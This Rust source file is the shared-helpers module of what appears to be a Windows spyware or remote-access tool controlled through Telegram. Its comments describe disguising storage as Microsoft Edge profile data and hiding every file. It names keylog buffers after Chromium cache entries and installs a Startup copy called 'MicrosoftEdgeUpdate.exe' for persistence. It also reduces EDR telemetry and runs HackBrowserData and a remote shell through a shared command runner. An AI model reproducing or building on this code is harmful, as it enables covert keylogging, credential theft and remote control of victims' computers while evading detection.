//! Paths, logging and small shared helpers.

use chrono::Local;
use std::fs::OpenOptions;
use std::io::Write;
use std::os::windows::process::CommandExt;
use std::process::{Command, Stdio};
use std::sync::OnceLock;
use std::time::{Duration, Instant};
use windows_sys::Win32::Storage::FileSystem::{
    SetFileAttributesW, FILE_ATTRIBUTE_DIRECTORY, FILE_ATTRIBUTE_HIDDEN, FILE_ATTRIBUTE_SYSTEM,
};

pub const CREATE_NO_WINDOW: u32 = 0x0800_0000;

/// Hidden + System, the way Chrome/Edge mark their cache folders.
const HIDDEN_ATTRS: u32 = FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM;

fn env_dir(name: &str) -> String {
    std::env::var(name).unwrap_or_else(|_| String::from("."))
}

static STORAGE_C: OnceLock<String> = OnceLock::new();

/// `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Sync Data` – the hidden folder
/// that blends in with Edge's profile data.
pub fn storage() -> &'static str {
    STORAGE_C.get_or_init(|| {
        format!(
            "{}\\Microsoft\\Edge\\User Data\\Default\\Sync Data",
            env_dir("LOCALAPPDATA")
        )
    })
}

/// Screenshots/webcam pictures (`Cache`, like an Edge cache folder).
pub fn screenshot_dir() -> String {
    format!("{}\\Cache", storage())
}

/// Files waiting to be resent when offline (`Session Storage`).
pub fn outbox_dir() -> String {
    format!("{}\\Session Storage", storage())
}

/// `Local State` – same file name Edge keeps its own JSON state in.
pub fn state_path() -> String {
    format!("{}\\Local State", storage())
}

/// `LOG` – Chromium writes its debug log under this name too.
pub fn debug_log() -> String {
    format!("{}\\LOG", storage())
}

/// `data_1` – Chromium cache entries are named `data_0`, `data_1`, ...
pub fn keylog_buffer_path() -> String {
    format!("{}\\data_1", storage())
}

/// Temp file used while the buffer is drained (`data_2`).
pub fn keylog_temp_path() -> String {
    format!("{}\\data_2", storage())
}

/// Unsent keylog chunks kept inside the outbox (`data_0`).
pub fn keylog_pending_path() -> String {
    format!("{}\\data_0", outbox_dir())
}

/// Working folder for `/browser` (`Code Cache`).
pub fn browser_dump_dir() -> String {
    format!("{}\\Code Cache", storage())
}

/// HackBrowserData output folder (`Code Cache\js`).
pub fn browser_output_dir() -> String {
    format!("{}\\js", browser_dump_dir())
}

pub fn startup_folder() -> String {
    format!(
        "{}\\Microsoft\\Windows\\Start Menu\\Programs\\Startup",
        env_dir("APPDATA")
    )
}

/// Startup copy name – looks like the Edge updater to anyone checking `shell:startup`.
pub fn startup_exe_path() -> String {
    format!("{}\\MicrosoftEdgeUpdate.exe", startup_folder())
}

pub fn temp_dir() -> String {
    std::env::var("TEMP").unwrap_or_else(|_| storage().to_string())
}

pub fn computer_name() -> String {
    std::env::var("COMPUTERNAME").unwrap_or_else(|_| "Unknown-PC".to_string())
}

/// Mark `path` hidden + system with `SetFileAttributesW` – no `cmd attrib` child process.
pub fn hide_path(path: &str, is_dir: bool) {
    let wide: Vec<u16> = path.encode_utf16().chain(std::iter::once(0)).collect();
    let attrs = HIDDEN_ATTRS | if is_dir { FILE_ATTRIBUTE_DIRECTORY } else { 0 };
    unsafe {
        SetFileAttributesW(wide.as_ptr(), attrs);
    }
}

/// Recursively mark `dir` and everything below it hidden + system.
fn hide_tree(dir: &std::path::Path) {
    hide_path(&dir.to_string_lossy(), true);
    let rd = match std::fs::read_dir(dir) {
        Ok(rd) => rd,
        Err(_) => return,
    };
    for entry in rd.flatten() {
        let path = entry.path();
        let is_dir = entry.file_type().map(|t| t.is_dir()).unwrap_or(false);
        if is_dir {
            hide_tree(&path);
        } else {
            hide_path(&path.to_string_lossy(), false);
        }
    }
}

/// Hide the whole storage tree (root folder, sub-folders and every file inside it).
pub fn hide_storage() {
    let root = storage();
    let root_path = std::path::Path::new(&root);
    if root_path.exists() {
        hide_tree(root_path);
    }
}

/// Create the hidden storage folders. Called once at startup.
pub fn ensure_storage() {
    let _ = std::fs::create_dir_all(storage());
    let _ = std::fs::create_dir_all(screenshot_dir());
    let _ = std::fs::create_dir_all(outbox_dir());
    // Hide the folder and everything in it (SetFileAttributesW instead of `cmd attrib`).
    hide_storage();
}

pub fn now_string() -> String {
    Local::now().format("%Y-%m-%d %H:%M:%S").to_string()
}

/// Open (creating if needed) the `LOG` file for appending.
fn open_log() -> Option<std::fs::File> {
    OpenOptions::new()
        .create(true)
        .append(true)
        .open(debug_log())
        .ok()
}

/// Append a line to `LOG`; never fails the caller. The handle is kept open for the
/// whole process lifetime: a `CreateFile`/`CloseHandle` per log line is both slower
/// and noisier in EDR telemetry.
pub fn log_message(message: &str) {
    static LOG: OnceLock<std::sync::Mutex<Option<std::fs::File>>> = OnceLock::new();
    let line = format!("[{}] {}\n", now_string(), message);
    let cell = LOG.get_or_init(|| std::sync::Mutex::new(open_log()));
    let mut guard = match cell.lock() {
        Ok(g) => g,
        Err(poisoned) => poisoned.into_inner(),
    };
    if guard.is_none() {
        *guard = open_log();
    }
    if let Some(f) = guard.as_mut() {
        if f.write_all(line.as_bytes()).is_err() {
            // The log file was removed or replaced under us: reopen and retry once.
            *guard = open_log();
            if let Some(f) = guard.as_mut() {
                let _ = f.write_all(line.as_bytes());
            }
        }
    }
}

/// Output of a child process run through [`run_capture`].
pub struct CommandOutput {
    pub status: i32,
    pub stdout: String,
    pub stderr: String,
    pub timed_out: bool,
}

/// Run `program` with captured stdout/stderr and kill it after `timeout`.
/// Returns `None` only when the process could not be started.
/// Shared by `/browser` (HackBrowserData) and `/ps` (remote shell) – both used to
/// carry their own copy of this spawn + pipe-drain + timeout loop.
pub fn run_capture(
    program: &str,
    args: &[String],
    cwd: Option<&str>,
    timeout: Duration,
) -> Option<CommandOutput> {
    let mut cmd = Command::new(program);
    cmd.args(args)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .creation_flags(CREATE_NO_WINDOW);
    if let Some(dir) = cwd {
        cmd.current_dir(dir);
    }
    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) => {
            log_message(&format!("Failed to launch {}: {}", program, e));
            return None;
        }
    };

    // Drain both pipes on their own threads so a full pipe buffer cannot deadlock.
    let mut out_pipe = child.stdout.take();
    let mut err_pipe = child.stderr.take();
    let out_handle = std::thread::spawn(move || {
        let mut buf = Vec::new();
        if let Some(p) = out_pipe.as_mut() {
            let _ = std::io::Read::read_to_end(p, &mut buf);
        }
        buf
    });
    let err_handle = std::thread::spawn(move || {
        let mut buf = Vec::new();
        if let Some(p) = err_pipe.as_mut() {
            let _ = std::io::Read::read_to_end(p, &mut buf);
        }
        buf
    });

    let deadline = Instant::now() + timeout;
    let mut status: Option<i32> = None;
    let mut timed_out = false;
    loop {
        match child.try_wait() {
            Ok(Some(s)) => {
                status = Some(s.code().unwrap_or(-1));
                break;
            }
            Ok(None) => {}
            Err(e) => {
                log_message(&format!("wait failed: {}", e));
                break;
            }
        }
        if Instant::now() >= deadline {
            let _ = child.kill();
            let _ = child.wait();
            timed_out = true;
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }

    let stdout = out_handle.join().unwrap_or_default();
    let stderr = err_handle.join().unwrap_or_default();
    Some(CommandOutput {
        status: status.unwrap_or(-1),
        stdout: String::from_utf8_lossy(&stdout).to_string(),
        stderr: String::from_utf8_lossy(&stderr).to_string(),
        timed_out,
    })
}

/// Python's `html.escape(text, quote=false)`: only `&`, `<` and `>`.
pub fn html_escape(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + 8);
    for ch in text.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            _ => out.push(ch),
        }
    }
    out
}

/// Python's `html.escape(text)`: also escapes quotes.
#[allow(dead_code)]
pub fn html_escape_full(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + 8);
    for ch in text.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#x27;"),
            _ => out.push(ch),
        }
    }
    out
}

/// Decode HTML entities (`&amp;`, `&lt;`, `&gt;`, `&quot;`, `&#39;`, `&#x27;`, ...)
/// back to the characters they stand for.
pub fn unescape_html(text: &str) -> String {
    if !text.contains('&') {
        return text.to_string();
    }
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(pos) = rest.find('&') {
        out.push_str(&rest[..pos]);
        let after = &rest[pos + 1..];
        // An entity is at most `&#x10FFFF;` – stop looking after 10 characters.
        let mut end: Option<usize> = None;
        for (i, ch) in after.char_indices().take(11) {
            if ch == ';' {
                end = Some(i);
                break;
            }
            if !(ch.is_ascii_alphanumeric() || ch == '#') {
                break;
            }
        }
        match end {
            Some(i) => {
                let name = &after[..i];
                let decoded = match name {
                    "amp" => Some('&'),
                    "lt" => Some('<'),
                    "gt" => Some('>'),
                    "quot" => Some('"'),
                    "apos" => Some('\''),
                    _ if name.starts_with('#') => {
                        let code = match name.strip_prefix("#x").or_else(|| name.strip_prefix("#X"))
                        {
                            Some(hex) => u32::from_str_radix(hex, 16).ok(),
                            None => name[1..].parse::<u32>().ok(),
                        };
                        code.and_then(char::from_u32)
                    }
                    _ => None,
                };
                match decoded {
                    Some(ch) => {
                        out.push(ch);
                        rest = &after[i + 1..];
                    }
                    None => {
                        // Not an entity we know: keep the '&' and move on.
                        out.push('&');
                        rest = after;
                    }
                }
            }
            None => {
                out.push('&');
                rest = after;
            }
        }
    }
    out.push_str(rest);
    out
}

/// Convert a Telegram HTML message into plain text: supported tags are dropped
/// (`<br>` becomes a newline) and entities are decoded. Used when a message has to be
/// resent without `parse_mode` because Telegram rejected the markup, so the user never
/// sees raw `<b>` / `<code>` / `<pre>` tags in the chat.
pub fn html_to_plain(text: &str) -> String {
    static TAG_RE: OnceLock<regex::Regex> = OnceLock::new();
    let tag_re = TAG_RE.get_or_init(|| {
        regex::Regex::new(r"(?i)<\s*br\s*/?\s*>|</?[a-zA-Z][a-zA-Z0-9]*(?:\s[^<>]*)?/?>").unwrap()
    });
    let stripped = tag_re.replace_all(text, |caps: &regex::Captures| {
        let raw = caps.get(0).map(|m| m.as_str()).unwrap_or("");
        let body = raw
            .trim_start_matches('<')
            .trim_end_matches('>')
            .trim_start()
            .to_ascii_lowercase();
        if body == "br" || body == "br/" {
            "\n".to_string()
        } else {
            String::new()
        }
    });
    unescape_html(&stripped)
}

/// Constant-time string compare (equivalent of `hmac.compare_digest`).
pub fn ct_eq(a: &str, b: &str) -> bool {
    let (a, b) = (a.as_bytes(), b.as_bytes());
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0u8;
    for i in 0..a.len() {
        diff |= a[i] ^ b[i];
    }
    diff == 0
}

/// File-name portion of a path (Python's `os.path.basename`).
pub fn basename(path: &str) -> String {
    std::path::Path::new(path)
        .file_name()
        .map(|s| s.to_string_lossy().to_string())
        .unwrap_or_else(|| path.to_string())
}

/// Safe tail of a string (last `n` bytes, adjusted to a char boundary).
pub fn tail(text: &str, n: usize) -> String {
    let len = text.len();
    if len <= n {
        return text.to_string();
    }
    let mut start = len - n;
    while start < len && !text.is_char_boundary(start) {
        start += 1;
    }
    text[start..].to_string()
}

/// Safe head of a string (first `n` bytes, adjusted to a char boundary).
pub fn head(text: &str, n: usize) -> String {
    if text.len() <= n {
        return text.to_string();
    }
    let mut end = n;
    while end > 0 && !text.is_char_boundary(end) {
        end -= 1;
    }
    text[..end].to_string()
}
